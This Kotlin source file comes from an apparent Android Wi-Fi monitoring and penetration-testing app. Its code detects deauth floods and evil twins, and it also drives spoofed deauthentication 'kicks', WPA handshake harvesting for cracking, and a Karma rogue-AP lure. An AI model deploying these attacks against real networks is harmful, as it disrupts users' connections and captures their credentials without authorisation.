        // Evidence in the mission log (user 2027-01-02: "stated explicitly
        // from the uploaded data"): the next upload proves the rehydration ran
        // and how many catches it found — no more guessing from here.
        MonitorMission.append(mission, "karma_rehydrated",
            "count=${karmaCatches.size}" + if (karmaCatches.isEmpty()) "" else
                " ssids=${karmaCatches.values.distinct().joinToString(",") { MonitorMission.escapeField(it) }}")
        updateNotification(AdapterStatus.notification(channels.toList(), 0))
        var lastNotificationMs = SystemClock.elapsedRealtime()
        serviceScope.launch {
            val initialFixes = LocationSnapshot.lastKnownCandidates(applicationContext).filter { fix ->
                SystemClock.elapsedRealtime() - fix.elapsedRealtimeNanos / 1_000_000 <= MonitorLocationPolicy.MAX_FIX_AGE_MS
            }
            val locations = AtomicReference(initialFixes.associateBy { it.provider ?: "unknown" })
            val locationHistory = AtomicReference(initialFixes)
            val onFix: (Location) -> Unit = { fix ->
                locations.updateAndGet { previous ->
                    val provider = fix.provider ?: "unknown"
                    val old = previous[provider]
                    if (old == null || fix.elapsedRealtimeNanos >= old.elapsedRealtimeNanos)
                        previous + (provider to Location(fix)) else previous
                }
                locationHistory.updateAndGet { previous ->
                    val last = previous.lastOrNull { it.provider == fix.provider }
                    if (last == null || fix.elapsedRealtimeNanos > last.elapsedRealtimeNanos)
                        (previous + Location(fix)).takeLast(512) else previous
                }
            }
            var locationSubscription = LocationSnapshot.requestUpdates(applicationContext, minDistanceM = 0f,
                includeFused = true, onLocation = onFix)
            val seenSampleTimes = mutableMapOf<String, Long>()
            val countedSampleTimes = mutableMapOf<String, Long>()
            val savedFixTimes = mutableMapOf<String, Long>()
            val awaitingFix = mutableMapOf<String, Long>()
            val knownLabels = mutableMapOf<String, String>()
            val snapshotMutex = Mutex()
            var lastSavedSnapshotAt = 0L
            var geoSampleCount = 0
            var receiverFixCount = 0
            var geoDiagnostics = MonitorGeoDiagnostics()
            val sampledMacs = mutableSetOf<String>()
            val knownApMacs = mutableSetOf<String>()
            var lastInsightBootMs = SystemClock.elapsedRealtime()
            var insightAnchor: MonitorLocationCandidate? = null
            var movePrompted = false
            // 👣 "With me": readings grouped by where the phone was. A
            // continued mission picks up its earlier places and alerts.
            val coTravel = MonitorCoTravel.Tracker()
            val coTravelFed = mutableMapOf<String, Long>()
            val coTravelAlerted = java.util.concurrent.ConcurrentHashMap.newKeySet<String>()
            // ⚠ "Threats near us" (docs/net-ops-threats.md): deauth/disassoc/
            // CSA senders over the thresholds, plus evil-twin topology (same
            // SSID on two BSSIDs, one BSSID on two channels). A continued
            // mission does not re-log threats it already logged.
            val threats = MonitorThreats.Tracker()
            val evilTwin = MonitorEvilTwin.Tracker()
            val threatAlerted = java.util.concurrent.ConcurrentHashMap.newKeySet<String>()
            // When each alerted evil-twin key's finding was last seen, for
            // the one-shot re-arm (MonitorEvilTwin.rearm). Poll-coroutine only.
            val twinGoneSince = HashMap<String, Long>()
            if (resumedMission != null) launch(Dispatchers.IO) {
                runCatching {
                    val earlier = MonitorEvidence.read(mission.log)
                    earlier.samples.sortedBy { it.atMs }.forEach { coTravel.add(it.mac, it.atMs, it.lat, it.lng, it.gpsAccuracyM) }
                    earlier.events.filter { it.event == CO_TRAVEL_EVENT }.forEach { coTravelAlerted += it.details.substringBefore(" ") }
                    // Rate threats key on "<kind> <mac>" (first two words);
                    // evil twins on "evil_twin <KIND> <ssid>", which may
                    // contain spaces, so cut at the summary separator instead.
                    earlier.events.filter { it.event == THREAT_EVENT }.forEach {
                        threatAlerted += if (it.details.startsWith("evil_twin ")) it.details.substringBefore(" · ")
                        else it.details.split(' ').take(2).joinToString(" ")
                    }
                }
            }
            val vendorTable = withContext(Dispatchers.IO) {
                runCatching { assets.open("oui.tsv").use { OuiTable.read(it) } }.getOrNull()
            }
            // Camera/smart-home patterns for the device guesses (SniffedDevices.catalog).
            withContext(Dispatchers.IO) { com.whyfi.app.signatures.LocalSignatures.catalog(applicationContext) }
            suspend fun snapshot(forceSave: Boolean = false) = snapshotMutex.withLock {
                if (locationSubscription == null) {
                    locationSubscription = LocationSnapshot.requestUpdates(applicationContext, minDistanceM = 0f,
                        includeFused = true, onLocation = onFix)
                }
                val deviceTsv = UsbMonitorNative.devices()
                val raw = withContext(Dispatchers.Default) {
                    SniffedDevices.parse(deviceTsv).map { d ->
                        d to SniffedDevices.guess(d) { vendorTable?.vendorOf(it) }
                    }
                }
                val nowMs = System.currentTimeMillis()
                if (forceSave || nowMs - lastSavedSnapshotAt >= 5_000) {
                    withContext(Dispatchers.IO) { MonitorMission.appendDeviceSnapshot(mission, deviceTsv) }
                    lastSavedSnapshotAt = nowMs
                }
                fun candidate(fix: Location) = MonitorLocationCandidate(fix.provider ?: "unknown",
                    fix.elapsedRealtimeNanos / 1_000_000, fix.latitude, fix.longitude,
                    if (fix.hasAccuracy() && fix.accuracy.isFinite() && fix.accuracy >= 0f)
                        fix.accuracy.toDouble() else 1_000.0,
                    if (fix.hasSpeed() && fix.speed.isFinite() && fix.speed >= 0f)
                        fix.speed.toDouble() else 15.0)
                val history = locationHistory.get()
                val freshReceiverFixes = history.mapNotNull { fix ->
                    val provider = fix.provider ?: "unknown"
                    val bootMs = fix.elapsedRealtimeNanos / 1_000_000
                    if (bootMs <= (savedFixTimes[provider] ?: 0L)) return@mapNotNull null
                    val selected = candidate(fix)
                    if (!selected.lat.isFinite() || !selected.lng.isFinite() ||
                        selected.lat !in -90.0..90.0 || selected.lng !in -180.0..180.0) return@mapNotNull null
                    val wallMs = System.currentTimeMillis() - SystemClock.elapsedRealtime() + bootMs
                    MonitorReceiverFix(wallMs, bootMs, provider, selected.lat, selected.lng,
                        selected.accuracyM, selected.speedMps)
                }
                if (freshReceiverFixes.isNotEmpty()) {
                    withContext(Dispatchers.IO) { MonitorMission.appendReceiverFixes(mission, freshReceiverFixes) }
                    receiverFixCount += freshReceiverFixes.size
                    freshReceiverFixes.forEach { fix -> savedFixTimes[fix.provider] =
                        maxOf(savedFixTimes[fix.provider] ?: 0L, fix.bootMs) }
                }
                val fixes = history.map(::candidate)
                val latestFixes = locations.get().values.map { fix ->
                    MonitorLocationCandidate(fix.provider ?: "unknown", fix.elapsedRealtimeNanos / 1_000_000,
                        fix.latitude, fix.longitude,
                        if (fix.hasAccuracy() && fix.accuracy.isFinite() && fix.accuracy >= 0f)
                            fix.accuracy.toDouble() else 1_000.0,
                        if (fix.hasSpeed() && fix.speed.isFinite() && fix.speed >= 0f)
                            fix.speed.toDouble() else 15.0)
                }
                val favorites = settingsRepository.monitorFavoriteMacs
                val newLabels = raw.filter { it.first.mac in favorites }.mapNotNull { (device, guess) ->
                    val name = MonitorMission.deviceName(device, guess)
                    if (knownLabels[device.mac] == name) null else {
                        knownLabels[device.mac] = name
                        device.mac to name
                    }
                }
                if (newLabels.isNotEmpty()) withContext(Dispatchers.IO) {
                    newLabels.forEach { (mac, name) -> MonitorMission.appendIdentity(mission, mac, name) }
                }
                val heardFavorites = raw.map { it.first }.filter { it.mac in favorites }
                geoDiagnostics = geoDiagnostics.copy(
                    favoriteDevicesHeard = heardFavorites.size,
                    favoriteWithoutRssi = heardFavorites.count { it.lastRssiBootMs == null },
                )
                var acceptedThisSnapshot = 0
                val newSamples = raw.mapNotNull { (device, _) ->
                    val bootMs = device.lastRssiBootMs ?: return@mapNotNull null
                    if (device.mac !in favorites || bootMs <= (seenSampleTimes[device.mac] ?: 0L)) return@mapNotNull null
                    if (bootMs > (countedSampleTimes[device.mac] ?: 0L)) {
                        countedSampleTimes[device.mac] = bootMs
                        geoDiagnostics = geoDiagnostics.copy(radioReadings = geoDiagnostics.radioReadings + 1)
                    }
                    val rssi = device.lastRssi ?: run {
                        geoDiagnostics = geoDiagnostics.copy(missingRssi = geoDiagnostics.missingRssi + 1)
                        return@mapNotNull null
                    }
                    val channel = device.lastRssiChannel?.takeIf { it > 0 } ?: run {
                        geoDiagnostics = geoDiagnostics.copy(missingChannel = geoDiagnostics.missingChannel + 1)
                        return@mapNotNull null
                    }
                    if (geoSampleCount + acceptedThisSnapshot >= 10_000) {
                        geoDiagnostics = geoDiagnostics.copy(sampleCap = geoDiagnostics.sampleCap + 1)
                        return@mapNotNull null
                    }
                    val selectedFix = MonitorLocationPolicy.select(fixes, bootMs) ?: run {
                        awaitingFix[device.mac] = bootMs
                        return@mapNotNull null
                    }
                    seenSampleTimes[device.mac] = bootMs
                    awaitingFix.remove(device.mac)
                    val wallMs = System.currentTimeMillis() - SystemClock.elapsedRealtime() + bootMs
                    acceptedThisSnapshot++
                    MonitorGeoSample(device.mac, wallMs, selectedFix.fix.lat, selectedFix.fix.lng,
                        selectedFix.fix.accuracyM, rssi, channel, selectedFix.fix.provider,
                        selectedFix.ageMs, selectedFix.fix.speedMps)
                }
                if (newSamples.isNotEmpty()) {
                    withContext(Dispatchers.IO) { MonitorMission.appendSamples(mission, newSamples) }
                    geoSampleCount += newSamples.size
                    sampledMacs += newSamples.map { it.mac }
                }
                geoDiagnostics = geoDiagnostics.copy(noMatchingFix = awaitingFix.size)
                val currentFix = MonitorLocationPolicy.select(latestFixes, SystemClock.elapsedRealtime())
                // Devices heard in the last 5 s are placed at the current fix
                // (one lookup per poll; ≤140 m off at 100 km/h).
                currentFix?.fix?.let { here ->
                    val nowBoot = SystemClock.elapsedRealtime()
                    val wallOffset = System.currentTimeMillis() - nowBoot
                    raw.forEach { (device, _) ->
                        val heard = device.lastRssiBootMs ?: return@forEach
                        if (heard <= (coTravelFed[device.mac] ?: 0L) || nowBoot - heard > 5_000) return@forEach
                        coTravelFed[device.mac] = heard
                        coTravel.add(device.mac, wallOffset + heard, here.lat, here.lng, here.accuracyM)
                    }
                }
                val coTravelTrails = coTravel.trails()
                // ⚠ Threats: drain the native deauth/disassoc/CSA events and
                // fold them; bootMs -> wall clock for the table, like coTravel.
                val threatTsv = UsbMonitorNative.threatEvents()
                if (threatTsv.isNotEmpty()) threats.add(MonitorThreats.parse(threatTsv))
                // Evil twin: fold the APs heard this poll (announced channel,
                // not the heard one — 1 Mbps beacons bleed onto adjacent
                // channels and would twin every strong AP).
                val nowBoot = SystemClock.elapsedRealtime()
                evilTwin.add(nowBoot, raw.map { it.first }.mapNotNull { d ->
                    if (!d.isAp || d.ssid.isBlank() || d.announcedChannel <= 0) return@mapNotNull null
                    if (d.lastRssiBootMs == null || nowBoot - d.lastRssiBootMs > 2_000) return@mapNotNull null
                    MonitorEvilTwin.Sighting(d.mac, d.ssid, d.announcedChannel)
                })
                val threatOffset = System.currentTimeMillis() - SystemClock.elapsedRealtime()
                // Unfiltered for the UI: an ⊘-ignored sender stays a dimmed
                // row with its ⚠ mark (un-ignorable there); alerting and the
                // mission log below use the filtered lists.
                val threatListAll = threats.threats(nowBoot)
                    .map { it.copy(firstMs = threatOffset + it.firstMs, lastMs = threatOffset + it.lastMs) }
                val twinListAll = evilTwin.twins(nowBoot)
                    .map { it.copy(firstMs = threatOffset + it.firstMs, lastMs = threatOffset + it.lastMs) }
                val threatList = threats.threats(nowBoot, settingsRepository.monitorThreatsIgnored)
                    .map { it.copy(firstMs = threatOffset + it.firstMs, lastMs = threatOffset + it.lastMs) }
                val twinList = evilTwin.twins(nowBoot, settingsRepository.monitorThreatsIgnored)
                    .map { it.copy(firstMs = threatOffset + it.firstMs, lastMs = threatOffset + it.lastMs) }
                val threatByMac = raw.associateBy { it.first.mac }
                threatList.filter { "${it.kind.name} ${it.sender}" !in threatAlerted }.forEach { t ->
                    threatAlerted += "${t.kind.name} ${t.sender}"
                    val name = threatByMac[t.sender]?.let { MonitorMission.deviceName(it.first, it.second) } ?: ""
                    withContext(Dispatchers.IO) {
                        MonitorMission.append(mission, THREAT_EVENT, "${t.kind.name} ${t.sender} $name · ${MonitorThreats.summary(t)}")
                    }
                    if (settingsRepository.monitorThreatsAlerts) {
                        val what = when (t.kind) {
                            MonitorThreats.Kind.CSA ->
                                if (t.broadcast) "Channel-switch burst: an AP is moving clients off ch ${t.channel} → ${t.lastReason}"
                                else "Channel-switch burst off ch ${t.channel} → ${t.lastReason}"
                            else -> if (t.broadcast) "Broadcast ${t.kind.label}s near you" else "${t.kind.label} burst near you"
                        }
                        showThreatAlert(what, "${t.kind.label}s from ${t.sender} · ${MonitorThreats.summary(t)}")
                    }
                }
                // One-shot per (kind, SSID): a same-SSID finding must not
                // suppress a later two-channels one for the same network. A
                // key whose finding has been gone past the re-arm window
                // drops first, so a transient (legit channel switch) cannot
                // mask a genuine twin appearing later in the same mission.
                MonitorEvilTwin.rearm(
                    threatAlerted,
                    twinList.map { "evil_twin ${it.kind.name} ${it.ssid}" }.toSet(),
                    twinGoneSince, nowBoot,
                ).forEach { threatAlerted.remove(it) }
                twinList.filter { "evil_twin ${it.kind.name} ${it.ssid}" !in threatAlerted }.forEach { tw ->
                    threatAlerted += "evil_twin ${tw.kind.name} ${tw.ssid}"
                    withContext(Dispatchers.IO) {
                        MonitorMission.append(mission, THREAT_EVENT, "evil_twin ${tw.kind.name} ${tw.ssid} · ${MonitorEvilTwin.summary(tw)}")
                    }
                    if (settingsRepository.monitorThreatsAlerts) {
                        val what = if (tw.kind == MonitorEvilTwin.Kind.SAME_SSID)
                            "Evil twin: \"${tw.ssid}\" on ${tw.bssids.size} APs"
                        else "One AP (${tw.ssid}) heard on channels ${tw.channels.joinToString(", ")}"
                        showThreatAlert(what, MonitorEvilTwin.summary(tw))
                    }
                }
                if (settingsRepository.monitorCoTravelAlerts) {
                    val minPlaces = settingsRepository.monitorCoTravelMinPlaces
                    val ignored = settingsRepository.monitorCoTravelIgnored
                    val hidden = settingsRepository.monitorHiddenApMacs
                    val byMac = raw.associateBy { it.first.mac }
                    coTravelTrails.filter { it.qualifies(minPlaces) && it.mac !in ignored && it.mac !in coTravelAlerted }.forEach { trail ->
                        val row = byMac[trail.mac]
                        if (row != null && MonitorApVisibility.isHidden(row.first, hidden)) return@forEach
                        coTravelAlerted += trail.mac
                        val name = row?.let { MonitorMission.deviceName(it.first, it.second) } ?: trail.mac
                        val summary = "${trail.places.size} places over ${MonitorCoTravel.spanLabel(trail.spanMs)}"
                        withContext(Dispatchers.IO) { MonitorMission.append(mission, CO_TRAVEL_EVENT, "${trail.mac} $name · $summary") }
                        showCoTravelAlert(trail.mac, name, summary)
                    }
                }
                val newAp = raw.count { it.first.isAp && knownApMacs.add(it.first.mac) } > 0
                val currentLocation = currentFix?.fix
                val moved = MonitorMovePrompt.moved(insightAnchor, currentLocation)
                if (newAp || moved) {
                    lastInsightBootMs = SystemClock.elapsedRealtime()
                    insightAnchor = currentLocation ?: insightAnchor
                    if (movePrompted) getSystemService(NotificationManager::class.java)
                        ?.cancel(MONITOR_MOVE_NOTIFICATION_ID)
                    movePrompted = false
                } else if (insightAnchor == null && currentLocation != null) {
                    insightAnchor = currentLocation
                }
                val suggestMove = !movePrompted && MonitorMovePrompt.shouldPrompt(
                    SystemClock.elapsedRealtime(), lastInsightBootMs, insightAnchor, currentLocation)
                if (suggestMove) {
                    movePrompted = true
                    showMonitorMoveSuggestion()
                    MonitorMission.append(mission, "move_suggested", "No new AP or distinct receiver position for 2 minutes")
                }
                val frames = UsbMonitorNative.stats().getOrElse(UsbMonitorNative.Stat.TOTAL.ordinal) { 0 }
                val nativeStats = UsbMonitorNative.stats()
                val channelFrames = UsbMonitorNative.perChannel().asList().chunked(2)
                    .filter { it.size == 2 }
                    .associate { (channel, count) -> channel.toInt() to count }
                _monitorState.update {
                    it.copy(frames = frames, channelFrames = channelFrames, devices = raw,
                        pcapBytes = nativeStats.getOrElse(UsbMonitorNative.Stat.PCAP_BYTES.ordinal) { 0 },
                        pcapTruncated = nativeStats.getOrElse(UsbMonitorNative.Stat.PCAP_TRUNCATED.ordinal) { 0 } != 0L,
                        eapolKeyFrames = nativeStats.getOrElse(UsbMonitorNative.Stat.EAPOL_KEY_FRAMES.ordinal) { 0 },
                        bfiFrames = nativeStats.getOrElse(UsbMonitorNative.Stat.BFI_VHT_FRAMES.ordinal) { 0 } +
                            nativeStats.getOrElse(UsbMonitorNative.Stat.BFI_HE_FRAMES.ordinal) { 0 },
                        bfiLinks = nativeStats.getOrElse(UsbMonitorNative.Stat.BFI_LINKS.ordinal) { 0 },
                        geoSamples = geoSampleCount,
                        receiverFixCount = receiverFixCount,
                        moveSuggested = movePrompted,
                        snapshotRevisionMs = lastSavedSnapshotAt,
                        locationFixes = latestFixes,
                        locationUpdatesRegistered = locationSubscription != null,
                        geoDiagnostics = geoDiagnostics,
                        coTravel = coTravelTrails,
                        threats = threatListAll,
                        evilTwins = twinListAll,
                        geoStatus = when {
                            favorites.isEmpty() -> "Radio snapshots and receiver fixes are saved for AP and client estimates"
                            currentFix == null -> "Waiting for a recent GPS/network/fused fix"
                            geoSampleCount >= 10_000 -> "Location sample cap reached"
                            else -> "${currentFix.fix.provider} location · ±${currentFix.effectiveAccuracyM.toInt()} m"
                        },
                        status = if (it.status == "Stopping…") it.status else "Receiving…")
                }
                // Says "capture", not "scan": this is the adapter, not a pass
                // of the phone's own radios. Throttled; Android rate-limits
                // notification updates anyway.
                if (SystemClock.elapsedRealtime() - lastNotificationMs >= MONITOR_NOTIFICATION_INTERVAL_MS) {
                    lastNotificationMs = SystemClock.elapsedRealtime()
                    updateNotification(AdapterStatus.notification(channels.toList(), raw.size))
                }
            }
            val poller = launch {
                var ticks = 0
                while (isActive) {
                    // Once a minute: memory, heat and battery (DeviceHealth).
                    if (ticks++ % 30 == 0) runCatching {
                        val health = com.whyfi.app.diagnostics.DeviceHealth.line(applicationContext)
                        withContext(Dispatchers.IO) {
                            MonitorMission.append(mission, "health", health)
                            com.whyfi.app.diagnostics.DiagnosticTrace.log(applicationContext, "USB capture health: $health")
                        }
                    }
                    delay(2_000)
                    snapshot()
                }
            }
            var result = ""
            try {
                result = withContext(Dispatchers.IO) {
                    UsbMonitorNative.run(
                        connection.fileDescriptor, cacheDir.absolutePath, "",
                        mission.pcap?.absolutePath.takeIf { recordPcap }.orEmpty(), channels, 400, durationMs,
                    )
                }
                snapshot(forceSave = true)
            } catch (e: Exception) {
                result = e.message ?: e.javaClass.simpleName
            } finally {
                synchronized(kickLock) {
                    // A pending one-shot bookkeeping stop is the capture's to
                    // record now (reason symmetry, final review 2026-12-23).
                    oneshotStopJob?.cancel()
                    if (_monitorState.value.kick != null) {
                        // The kick dies with the capture — user stop or
                        // self-termination both land here. kickStop returns
                        // the loop's true total (the counter outlives the
                        // capture) and joins its exited-but-unjoined thread.
                        val frames = runCatching { UsbMonitorNative.kickStop() }.getOrDefault(0)
                        logMonitorEvent(KICK_STOP_EVENT, "frames=$frames reason=capture-end")
                        _monitorState.update { it.copy(kick = null) }
                    }
                    // 🧲 The lure dies with the capture too (final review:
                    // otherwise the driver spins on a dead arm, the spinner
                    // outlives the mission, and karma_stop never lands).
                    if (_monitorState.value.karma != null) {
                        karmaGen.incrementAndGet()
                        karmaJob?.cancel()
                        karmaJob = null
                        val m = karmaMachine
                        karmaMachine = null
                        runCatching { UsbMonitorNative.karmaDisarm() }
                        logMonitorEvent(KARMA_STOP_EVENT,
                            "reason=capture-end pairs=${m?.caughtPairs ?: 0} clients=${m?.clients?.size ?: 0}")
                        _monitorState.update { it.copy(karma = null) }
                    }
                }
                poller.cancelAndJoin()
                (getSystemService(NotificationManager::class.java))?.cancel(MONITOR_MOVE_NOTIFICATION_ID)
                locationSubscription?.close()
                connection.close()
                val finished = _monitorState.value.copy(running = false, status = if (result.isEmpty()) "Finished" else "Failed: $result")
                _monitorState.value = finished.copy(running = true, status = "Saving capture…")
                val saved = withContext(Dispatchers.IO) {
                    runCatching {
                        settingsRepository.monitorFavoriteMacs.sorted().forEach { MonitorMission.append(mission, "mission_target", it) }
                        sampledMacs.sorted().forEach { MonitorMission.append(mission, "mission_target", it) }
                        MonitorMission.append(mission, "monitor_finished", "status=${finished.status} frames=${finished.frames}")
                        MonitorMission.saveCaptureSummary(mission, finished)
                    }
                }
                _monitorState.value = finished.copy(
                    reportPath = null,
                    status = if (saved.isFailure) "${finished.status}; capture statistics could not be saved" else finished.status,
                )
                if (settingsRepository.monitorAutoUpload && settingsRepository.isConfigured) runCatching {
                    com.whyfi.app.usbmon.MonitorUploadWorker.enqueue(applicationContext, mission.directory.name, mission.pcap?.isFile == true)
                }
                monitorMission = null
                stopIfNothingKeepsUsAlive()
            }
        }
    }

    fun stopMonitor(reason: String = "user") {
        if (_monitorState.value.running) {
            monitorMission?.let { MonitorMission.append(it, "monitor_stop_requested", reason) }
            _monitorState.update { it.copy(status = "Stopping…") }
            UsbMonitorNative.stop()
        }
    }

    fun clearFinishedMonitor() {
        if (!_monitorState.value.running) _monitorState.value = MonitorUiState()
    }

    /** Records an operator decision for later mission replay; never uploads it here. */
    fun logMonitorEvent(event: String, details: String = "") {
        monitorMission?.let { MonitorMission.append(it, event, details) }
    }

    /** ⚡ Kick (Net ops): spoofed deauth/disassoc from [apMac] to
     * [clientMac] (or its whole BSS when empty). Always available, no arm
     * mode (user, 2026-12-22). Returns frames sent, -1 when no capture
     * runs. Authorized engagements only — DISCLAIMER.md. */
    fun kick(apMac: String, clientMac: String, count: Int = 16, disassoc: Boolean = false): Int {
        val sent = runCatching { UsbMonitorNative.kick(apMac, clientMac, count, disassoc) }.getOrDefault(-1)
        if (sent > 0) logMonitorEvent(KICK_EVENT,
            "ap=$apMac client=${if (clientMac.isBlank()) "all" else clientMac} frames=$sent ${if (disassoc) "disassoc" else "deauth"}")
        return sent
    }

    /** ⚡ Continuous kick ([mode] deauth bursts and/or a CSA beacon train,
     * paced by [intensity]: 1x = one burst then the native loop stops
     * itself; continuous = a tick every 250 ms; aggressive = 100 ms with
     * doubled frames) "from" [target]'s AP to its client or whole BSS,
     * until [kickStop] or the capture ends. Returns the native code: the
     * held channel (≥ 1), 0 when it runs unheld, -1 no capture / TX never
     * armed / bad AP MAC, -2 CSA with no usable channel. On ≥ 0 the kick
     * goes live ([MonitorUiState.kick]) and a kick_start mission event is
     * logged. Authorized engagements only — DISCLAIMER.md. */
    fun kickStart(target: MonitorKick.Target, mode: MonitorKickMode,
                  intensity: MonitorKickIntensity = MonitorKickIntensity.CONTINUOUS): Int = synchronized(kickLock) {
        if (!_monitorState.value.running) return@synchronized -1
        // A newer kick owns the stop bookkeeping: cancel a pending one-shot's
        // delayed stop so it can never kill this kick instead of its own.
        oneshotStopJob?.cancel()
        val code = runCatching { UsbMonitorNative.kickStart(target.ap, target.client, mode.native, intensity.native) }
            .getOrDefault(-1)
        if (code >= 0) {
            // The new kick owns the radio: end any running 🔑 harvest watcher
            // (it would race this kick's state — review 2026-12-30). Only on
            // success: a failed replacement must leave the old harvest armed.
            harvestJob?.cancel()
            harvestJob = null
            // A replaced kick's stop precedes the new start in the timeline —
            // the old loop's frames survive only in this one-shot read.
            val replaced = runCatching { UsbMonitorNative.kickReplaced() }.getOrDefault(0)
            if (replaced > 0)
                logMonitorEvent(KICK_STOP_EVENT, "frames=$replaced reason=replaced")
            logMonitorEvent(KICK_START_EVENT,
                "ap=${target.ap} client=${if (target.broadcast) "all" else target.client} mode=${mode.label} intensity=${intensity.label}")
            val started = KickState(target.ap, target.client, mode.label, intensity.label)
            // A plain kick replaces any harvest context (its watcher was
            // canceled above); harvestStart sets its own state after this.
            _monitorState.update { it.copy(kick = started, harvest = null) }
            if (intensity == MonitorKickIntensity.ONE_SHOT) {
                // The native loop already stopped itself; this only joins it,
                // reads the true frame count and closes the log entry. The
                // identity check keeps a delayed stop from touching a newer
                // kick started within the window.
                oneshotStopJob = serviceScope.launch {
                    delay(600)
                    synchronized(kickLock) {
                        // Atomic with kickStart: a newer kick started in the
                        // same instants owns the state, and this stop must
                        // not touch it.
                        if (_monitorState.value.kick == started) {
                            val frames = runCatching { UsbMonitorNative.kickStop() }.getOrDefault(0)
                            logMonitorEvent(KICK_STOP_EVENT, "frames=$frames reason=oneshot")
                            _monitorState.update { it.copy(kick = null) }
                        }
                    }
                }
            }
        }
        return code
    }

    /** ⚡ Stops the running continuous kick (explicit stop — a replacement
     * logs reason=replaced, the capture's own end reason=capture-end). Logs
     * the frames it sent and clears [MonitorUiState.kick]; works also after
     * the capture ended (native keeps the counter alive). */
    fun kickStop(): Int = synchronized(kickLock) {
        // A one-shot's delayed bookkeeping is obsolete the moment the user
        // stops explicitly — the reason=user entry below is the record.
        oneshotStopJob?.cancel()
        // A ⚡ stop also ends a running harvest (its watcher would race the
        // stopped kick — review 2026-12-30).
        harvestJob?.cancel()
        harvestJob = null
        // No kick in the state = nothing to stop (the capture-end path keeps
        // its own condition and calls native itself): return early rather
        // than log a spurious stop.
        if (_monitorState.value.kick == null) return@synchronized 0
        val frames = runCatching { UsbMonitorNative.kickStop() }.getOrDefault(0)
        logMonitorEvent(KICK_STOP_EVENT, "frames=$frames reason=user")
        _monitorState.update { it.copy(kick = null, harvest = null) }
        return frames
    }

    // 🔑 Harvest (handshake harvest): kick the target pair and watch the
    // native per-pair mask until the 4-way is crackable — or give up.
    private var harvestJob: kotlinx.coroutines.Job? = null

    /** 🔑 Starts a harvest: a continuous deauth kick (the same machinery as
     *  ⚡) plus a watcher that stops it the moment the pair's handshake is
     *  crackable. A broadcast target (empty client) watches every client of
     *  the AP. A second start replaces the running harvest, like a kick.
     *  Returns the kickStart code (≥ 0 = live). Authorized engagements
     *  only — DISCLAIMER.md. */
    fun harvestStart(target: MonitorKick.Target,
                    timeoutMs: Long = MonitorHarvest.DEFAULT_TIMEOUT_MS): Int = synchronized(kickLock) {
        harvestJob?.cancel()
        val code = kickStart(target, MonitorKickMode.DEAUTH, MonitorKickIntensity.CONTINUOUS)
        if (code >= 0) {
            logMonitorEvent(HARVEST_START_EVENT,
                "ap=${target.ap} client=${if (target.broadcast) "all" else target.client} timeout=${timeoutMs}")
            val state = MonitorHarvest.HarvestState(target.ap, target.client, android.os.SystemClock.elapsedRealtime())
            _monitorState.update { it.copy(harvest = state) }
            harvestJob = serviceScope.launch {
                while (kotlinx.coroutines.currentCoroutineContext().isActive) {
                    kotlinx.coroutines.delay(500)
                    // The capture ended under us: kickStop's capture-end
                    // path already closed the bookkeeping.
                    if (!_monitorState.value.running) break
                    val mask = harvestMask(target)
                    val elapsed = android.os.SystemClock.elapsedRealtime() - state.startedAtElapsedMs
                    // A reached decision ENDS the watcher — without the
                    // return the loop would re-fire finishHarvest every
                    // 500 ms (review 2026-12-30).
                    when (MonitorHarvest.decide(target, mask, elapsed, timeoutMs)) {
                        MonitorHarvest.HarvestDecision.COMPLETE -> {
                            finishHarvest(state, "complete"); return@launch
                        }
                        MonitorHarvest.HarvestDecision.TIMEOUT -> {
                            finishHarvest(state, "timeout"); return@launch
                        }
                        MonitorHarvest.HarvestDecision.WAIT -> {}
                    }
                }
            }
        }
        return code
    }

    /** 🔑 Explicit stop (user or a replacing action). */
    fun harvestStop() = synchronized(kickLock) {
        harvestJob?.cancel()
        harvestJob = null
        val frames = runCatching { UsbMonitorNative.kickStop() }.getOrDefault(0)
        logMonitorEvent(KICK_STOP_EVENT, "frames=$frames reason=user")
        _monitorState.update { it.copy(kick = null, harvest = null) }
        frames
    }

    private fun finishHarvest(state: MonitorHarvest.HarvestState, reason: String) = synchronized(kickLock) {
        // Identity guard (the one-shot kick's pattern): only this watcher's
        // own harvest is closed — a replaced one owns its bookkeeping.
        if (_monitorState.value.harvest != state) return@synchronized
        harvestJob = null
        val frames = runCatching { UsbMonitorNative.kickStop() }.getOrDefault(0)
        logMonitorEvent(KICK_STOP_EVENT, "frames=$frames reason=harvest")
        logMonitorEvent(HARVEST_STOP_EVENT, "reason=$reason")
        _monitorState.update { it.copy(kick = null, harvest = state.copy(result = reason)) }
    }

    // 🧲 Karma lure (plan Task 5): the rogue-AP driver. One active radio op
    // like wpsStart — replaces a kick/harvest, native refuses wps while
    // armed. The machine (usbmon/Karma) is pure; this is the drain→machine→
    // karmaSend loop, 200 ms tick. karmaSend both transmits AND records into
    // the capture + 🔑 evidence (TX does not loop back over the air).
    private var karmaJob: kotlinx.coroutines.Job? = null
    private var karmaOurMacV = ""
    private val karmaGen = java.util.concurrent.atomic.AtomicLong(0)
    private var karmaMachine: com.whyfi.app.usbmon.Karma? = null

    fun karmaStart(target: KarmaTarget): Int = synchronized(kickLock) {
        if (!_monitorState.value.running) return@synchronized -1
        harvestStop()
        // An armed WPS exchange is replaced: stop it SYNCHRONOUSLY — the
        // cancelled coroutine's finally disarms too late for this arm's
        // wpsArmed() check (final review: the -1 was nondeterministic).
        if (_monitorState.value.wps != null) {
            wpsGen.incrementAndGet()
            wpsJob?.cancel()
            runCatching { UsbMonitorNative.wpsDisarm() }
            logMonitorEvent(WPS_RESULT_EVENT, "reason=replaced")
            _monitorState.update { it.copy(wps = null) }
        }
        karmaJob?.cancel()  // a stale loop must not drain or transmit (review)
        val gen = karmaGen.incrementAndGet()
        val our = karmaOurMac()
        val machine = com.whyfi.app.usbmon.Karma(
            macBytes(our), target.ssid, target.rsnIes,
        )
        val arm = runCatching { UsbMonitorNative.karmaArm(our, target.channel) }.getOrDefault(-1)
        if (arm != 0) return@synchronized -1
        karmaMachine = machine
        logMonitorEvent(KARMA_START_EVENT, "ssid=${target.ssid?.let { com.whyfi.app.usbmon.MonitorMission.escapeField(it) } ?: "*"} channel=${target.channel} our=$our")
        _monitorState.update {
            // The catch map is CLIENT-keyed and ACCUMULATES across lure runs
            // (user 2027-01-02: "I don't see lured pairs" — the old reset
            // wiped earlier catches and seeded a bogus our-MAC entry).
            it.copy(karma = KarmaState(target.ssid, target.channel), karmaSsids = it.karmaSsids)
        }
        karmaJob = serviceScope.launch(kotlinx.coroutines.Dispatchers.IO) {
            try {
                runKarma(gen, our, machine)
            } finally {
